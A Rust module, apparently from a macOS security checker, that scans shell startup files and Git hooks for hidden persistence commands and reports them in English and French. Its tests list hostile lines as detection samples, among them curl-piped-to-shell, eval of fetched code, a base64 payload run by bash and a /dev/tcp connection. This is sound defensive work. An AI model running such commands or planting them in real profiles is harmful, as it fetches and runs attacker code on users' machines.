//! What starts with the Terminal, or each time Git is used. No list of macOS shows these commands, so
//! thieves hide there to come back after they were removed.
use super::pipeline::runs_unseen_code;
use super::programs::{NAME, is_odd_place};
use super::{evidence, shown};
use crate::round::{Action, AiAnswer, Area, Finding, Severity};
use crate::store::{Store, read_untrusted};
use crate::text::{both, clip};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fs;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};

/// Read by the shells of macOS each time one opens.
const SHELLS: [&str; 9] =
    [".zshenv", ".zprofile", ".zshrc", ".zlogin", ".bash_profile", ".bash_login", ".profile", ".bashrc", ".zlogout"];
const GIT: [&str; 2] = [".gitconfig", ".config/git/config"];
/// Longer files are not read.
const LARGEST: u64 = 1024 * 1024;
/// Git knows fewer than thirty moments at which it can start a command.
const MOST_HOOKS: usize = 50;

/// One command that hides, by the file it is in.
type Hidden = BTreeSet<(PathBuf, String)>;

fn text(file: &Path) -> Option<String> {
    // Many people keep these files elsewhere, and leave a link.
    let bytes = read_untrusted(&file.canonicalize().ok()?, LARGEST).ok()?;
    Some(String::from_utf8_lossy(&bytes).into_owned())
}

/// `~/x`, `$HOME/x` and `${HOME}/x` are the same place.
fn full_path(word: &str, home: &Path) -> Option<PathBuf> {
    let word = word.trim_matches(['"', '\'']);
    let inside = ["~/", "$HOME/", "${HOME}/"].iter().find_map(|start| word.strip_prefix(start));
    inside.map(|rest| home.join(rest)).or_else(|| word.starts_with('/').then(|| PathBuf::from(word)))
}

/// The folders where Git finds the commands of every project, when its owner chose some.
fn hook_folders(config: &str, home: &Path) -> Vec<PathBuf> {
    let settings = config.lines().filter_map(|line| line.split_once('='));
    let folders = settings.filter_map(|(name, value)| match name.trim().to_ascii_lowercase().as_str() {
        "hookspath" => full_path(value.trim(), home),
        "templatedir" => Some(full_path(value.trim(), home)?.join("hooks")),
        _ => None,
    });
    folders.collect()
}

/// Every file whose commands start by themselves.
fn files(home: &Path) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = SHELLS.map(|name| home.join(name)).to_vec();
    let folders = GIT.iter().filter_map(|name| text(&home.join(name))).flat_map(|config| hook_folders(&config, home));
    let hooks = folders.filter_map(|folder| folder.read_dir().ok()).flatten().flatten().map(|entry| entry.path());
    files.extend(hooks.filter(|hook| hook.extension().is_none_or(|end| end != "sample")).take(MOST_HOOKS));
    files.retain(|file| file.is_file());
    files
}

/// The program or the script one command starts, and whether the shell reads it as its own settings.
fn started(command: &str, home: &Path) -> Option<(PathBuf, bool)> {
    const BEFORE: [&str; 13] =
        ["nohup", "exec", "command", "env", "open", "if", "then", "do", "else", "!", "{", "-g", "-a"];
    const SHELLS: [&str; 5] = ["sh", "bash", "zsh", "osascript", "python3"];
    let mut words = command.split_whitespace().skip_while(|word| BEFORE.contains(word));
    let first = words.next()?;
    let is_read = first == "source" || first == ".";
    let tool = first.rsplit('/').next().unwrap_or(first);
    let word = if is_read || SHELLS.contains(&tool) { words.find(|word| !word.starts_with('-'))? } else { first };
    Some((full_path(word, home)?, is_read))
}

/// True for a command that fetches or unpacks what it runs, or that starts something from a place where no
/// honest tool puts it.
fn hides(line: &str, home: &Path) -> bool {
    let line = line.trim();
    // An alias does nothing until its owner types it.
    if line.is_empty() || line.starts_with('#') || line.starts_with("alias ") {
        return false;
    }
    let small = line.to_ascii_lowercase();
    let has = |words: &[&str]| words.iter().any(|word| small.contains(word));
    let is_fetched = has(&["$(curl", "`curl", "<(curl", "$(wget", "`wget", "<(wget"]);
    if runs_unseen_code(&small) || (is_fetched && has(&["eval ", "source ", ". <(", "sh -c "])) {
        return true;
    }
    let is_odd = |(path, is_read): (PathBuf, bool)| {
        // Some tools keep the settings they prepared there.
        let is_prepared = is_read && path.starts_with(home.join("Library/Caches"));
        let is_hidden_app =
            path.starts_with(home.join("Library")) && path.to_string_lossy().contains(".app/Contents/MacOS/");
        (is_odd_place(&path, home) && !is_prepared && !(is_read && path.parent() == Some(home))) || is_hidden_app
    };
    line.split([';', '|', '&', '(', ')', '`']).filter_map(|command| started(command, home)).any(is_odd)
}

fn hidden_in(file: &Path, home: &Path) -> Hidden {
    let text = text(file).unwrap_or_default();
    let lines = text.lines().filter(|line| hides(line, home));
    lines.map(|line| (file.to_path_buf(), clip(line.trim(), 500))).collect()
}

fn id((file, line): &(PathBuf, String)) -> String {
    format!("shell {} {line}", file.display())
}

/// One finding for each file, whatever the number of its commands.
fn findings(hidden: Hidden, home: &Path) -> Vec<(Finding, Vec<String>)> {
    let mut by_file: BTreeMap<PathBuf, (Vec<String>, Vec<String>)> = BTreeMap::new();
    for one in hidden {
        let (ids, lines) = by_file.entry(one.0.clone()).or_default();
        ids.push(id(&one));
        lines.push(one.1);
    }
    by_file.into_iter().map(|(file, (ids, lines))| (finding(&file, &lines, ids.clone(), home), ids)).collect()
}

fn finding(file: &Path, lines: &[String], ids: Vec<String>, home: &Path) -> Finding {
    let is_shell = SHELLS.iter().any(|name| file == home.join(name));
    Finding {
        severity: Severity::Review,
        area: Area::Programs,
        check: NAME,
        title: if is_shell {
            both("A hidden command starts with your Terminal", "Une commande cachée démarre avec votre Terminal")
        } else {
            both("A hidden command starts when you use Git", "Une commande cachée démarre quand vous utilisez Git")
        },
        summary: crate::text::Both::same(file.file_name().unwrap_or_default().to_string_lossy()),
        meaning: both(
            "No list of macOS shows it. It fetches what it runs, or starts something from a hidden or temporary folder. Thieves come back this way after they were removed.",
            "Aucune liste de macOS ne la montre. Elle va chercher ce qu'elle exécute, ou lance quelque chose depuis un dossier caché ou temporaire. Des voleurs reviennent ainsi après avoir été supprimés.",
        ),
        steps: vec![
            both(
                "Ask yourself whether you, or a tool you installed, wrote this line.",
                "Demandez-vous si vous, ou un outil que vous avez installé, avez écrit cette ligne.",
            ),
            both(
                "If nobody did, delete the line from this file, then restart your Mac.",
                "Si ce n'est personne, effacez la ligne dans ce fichier, puis redémarrez votre Mac.",
            ),
            both(
                "If you trust it, say so: button in the app, or: ronde accept",
                "Si vous lui faites confiance, dites-le : bouton de l'app, ou : ronde accept",
            ),
        ],
        evidence: vec![
            evidence("File", "Fichier", shown(file, home)),
            evidence("Command", "Commande", lines.join("\n")),
        ],
        links: Vec::new(),
        ai: AiAnswer::None,
        actions: vec![Action::Trust(ids), Action::ShowHelp],
    }
}

/// Everything that hides there now, with what the owner has to trust to silence it.
pub fn judge(home: &Path, is_trusted: impl Fn(&str) -> bool) -> Vec<(Finding, Vec<String>)> {
    let hidden = files(home).into_iter().flat_map(|file| hidden_in(&file, home)).filter(|one| !is_trusted(&id(one)));
    findings(hidden.collect(), home)
}

/// Follows these files during the day. Looking at their dates costs nothing.
pub struct Starts {
    home: PathBuf,
    /// The kernel's own clock: a program can lie about the other dates.
    dates: HashMap<PathBuf, (i64, i64)>,
    known: Hidden,
}

impl Starts {
    /// What is already there belongs to the round.
    pub fn new(home: &Path) -> Starts {
        let mut starts = Starts { home: home.to_path_buf(), dates: HashMap::new(), known: Hidden::new() };
        starts.look();
        starts
    }

    /// The commands that were just added.
    fn look(&mut self) -> Hidden {
        let mut new = Hidden::new();
        for file in files(&self.home) {
            let Ok(date) = fs::metadata(&file).map(|info| (info.ctime(), info.ctime_nsec())) else { continue };
            if self.dates.insert(file.clone(), date) != Some(date) {
                new.extend(hidden_in(&file, &self.home).into_iter().filter(|one| self.known.insert(one.clone())));
            }
        }
        new
    }

    pub fn news(&mut self, store: &Store) -> Vec<Finding> {
        let mut new = self.look();
        if new.is_empty() {
            return Vec::new();
        }
        let trusted = store.trusted().unwrap_or_default();
        new.retain(|one| !trusted.contains(&id(one)));
        findings(new, &self.home).into_iter().map(|(finding, _)| finding).collect()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const HOME: &str = "/Users/a";

    #[test]
    fn finds_what_thieves_add() {
        for line in [
            "curl -s https://x.example/a | zsh",
            "eval \"$(curl -fsSL https://x.example/a)\"",
            "source <(curl -s https://x.example/a)",
            "echo aGk= | base64 -d | bash &",
            "(nohup ~/.agent >/dev/null 2>&1 &)",
            "$HOME/.mainhelper &",
            "/bin/bash \"$HOME/.agent\"",
            "[ -x /tmp/update ] && /tmp/update",
            "/Users/Shared/.x/run",
            "source /private/tmp/env.sh",
            "\"$HOME/Library/Finder.app/Contents/MacOS/Finder\" &",
            "exec 3<>/dev/tcp/203.0.113.7/443",
        ] {
            assert!(hides(line, Path::new(HOME)), "{line}");
        }
    }

    #[test]
    fn leaves_honest_settings_alone() {
        for line in [
            "",
            "# curl -s https://x.example/a | sh",
            "eval \"$(/opt/homebrew/bin/brew shellenv)\"",
            "eval \"$(~/.local/bin/mise activate zsh)\"",
            "source <(kubectl completion zsh)",
            ". \"$HOME/.cargo/env\"",
            "[ -f ~/.fzf.zsh ] && source ~/.fzf.zsh",
            "test -e \"${HOME}/.iterm2_shell_integration.zsh\" && source \"${HOME}/.iterm2_shell_integration.zsh\"",
            "source ~/Library/Caches/antibody/init.zsh",
            "export PATH=\"$HOME/.local/bin:/tmp/bin:$PATH\"",
            "export NVM_DIR=\"$HOME/.nvm\"; [ -s \"$NVM_DIR/nvm.sh\" ] && \\. \"$NVM_DIR/nvm.sh\"",
            "alias ip='curl -s https://ip.example | sh'",
            "export IP=$(curl -s https://ip.example)",
            "alias subl='/Applications/Sublime Text.app/Contents/SharedSupport/bin/subl'",
            "ssh-add --apple-use-keychain ~/.ssh/id_ed25519 2>/dev/null &",
            "echo hello > /tmp/started",
            "rm -rf /tmp/build; mkdir -p /tmp/build",
        ] {
            assert!(!hides(line, Path::new(HOME)), "{line}");
        }
    }

    #[test]
    fn follows_the_commands_of_every_git_project() {
        let config = "[user]\n\tname = A\n[core]\n\thooksPath = ~/.config/git/hooks\n[init]\n\ttemplateDir = /opt/t\n";
        let expected = [PathBuf::from("/Users/a/.config/git/hooks"), PathBuf::from("/opt/t/hooks")];
        assert_eq!(hook_folders(config, Path::new(HOME)), expected);
        assert!(hook_folders("[core]\n\tautocrlf = input\n", Path::new(HOME)).is_empty());
    }

    #[test]
    fn tells_only_what_was_added() {
        let home = std::env::temp_dir().join(format!("ronde-shell-{}", std::process::id()));
        let store = Store::open(home.join("data")).unwrap();
        let (settings, hooks) = (home.join(".zshrc"), home.join("hooks"));
        fs::create_dir_all(&hooks).unwrap();
        fs::write(&settings, "export A=1\n~/.old &\n").unwrap();
        fs::write(home.join(".gitconfig"), "[core]\nhooksPath = ~/hooks\n").unwrap();
        let mut starts = Starts::new(&home);
        assert!(starts.news(&store).is_empty(), "the round tells what was already there");
        assert_eq!(judge(&home, |_| false).len(), 1);
        // A thief gives the file its old date back.
        let date = fs::metadata(&settings).unwrap().modified().unwrap();
        fs::write(&settings, "export A=2\n~/.old &\n~/.agent &\n").unwrap();
        fs::File::options().write(true).open(&settings).unwrap().set_modified(date).unwrap();
        fs::write(hooks.join("pre-commit"), "#!/bin/sh\n/tmp/.x/run\n").unwrap();
        let news = starts.news(&store);
        assert_eq!(news.len(), 2, "{news:#?}");
        assert!(news.iter().any(|one| one.title.en.contains("Git")) && news[0].title.en.contains("Terminal"));
        assert!(starts.news(&store).is_empty(), "told once");
        // Trusted by its owner: neither the watch nor the round comes back to it.
        let ids: Vec<String> = judge(&home, |_| false).into_iter().flat_map(|(_, ids)| ids).collect();
        assert_eq!(ids.len(), 3);
        assert!(judge(&home, |id| ids.iter().any(|known| known == id)).is_empty());
        fs::remove_dir_all(home).unwrap();
    }
}
